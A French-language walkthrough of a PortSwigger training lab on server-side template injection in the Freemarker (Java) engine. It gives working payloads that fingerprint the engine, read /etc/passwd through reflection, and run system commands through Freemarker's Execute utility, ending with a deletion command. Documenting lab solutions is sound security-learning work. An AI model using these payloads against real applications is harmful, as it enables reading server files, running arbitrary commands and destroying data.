---
icon: brackets-curly
---

# SSTI utilisant la documentation du moteur (Java)

### Server-side template injection using documentation

{% embed url="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation" %}

Ce laboratoire présente une vulnérabilité **SSTI**. L’objectif est d’identifier le moteur de template utilisé, de consulter sa documentation pour comprendre comment exécuter du code arbitraire, puis de supprimer le fichier _morale.txt_ dans le répertoire de Carlos.\
Les identifiants fournis sont : **content-manager : C0nt3ntM4n4g3r**.

<figure><img src="../../.gitbook/assets/image (290).png" alt=""><figcaption></figcaption></figure>

### **Analyse du template**

Dans les commentaires, une expression est rendue par le moteur :

* Test simple :

```java
${7*7}
```

<figure><img src="../../.gitbook/assets/image (291).png" alt=""><figcaption></figcaption></figure>

* Une erreur révèle que le moteur employé est **Freemarker (Java)**.
* Une nouvelle expression comme `${7*a}` confirme l’interprétation du template.

```java
${7*a}
```

<figure><img src="../../.gitbook/assets/image (292).png" alt=""><figcaption></figcaption></figure>

#### **Lecture de fichiers**

Pour lire le fichier _/etc/passwd_, on utilise les méthodes accessibles via l’objet :

```java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}
```

<figure><img src="../../.gitbook/assets/image (293).png" alt=""><figcaption></figcaption></figure>

#### **Exécution de commandes**

Freemarker permet d’invoquer l’utilitaire `Execute` :

```java
${"freemarker.template.utility.Execute"?new()("id")}
```

<figure><img src="../../.gitbook/assets/image (294).png" alt=""><figcaption></figcaption></figure>

#### **Suppression du fichier cible**

Pour supprimer _morale.txt_ dans le répertoire de Carlos :

```java
${"freemarker.template.utility.Execute"?new()("rm /home/carlos/morale.txt")}
```
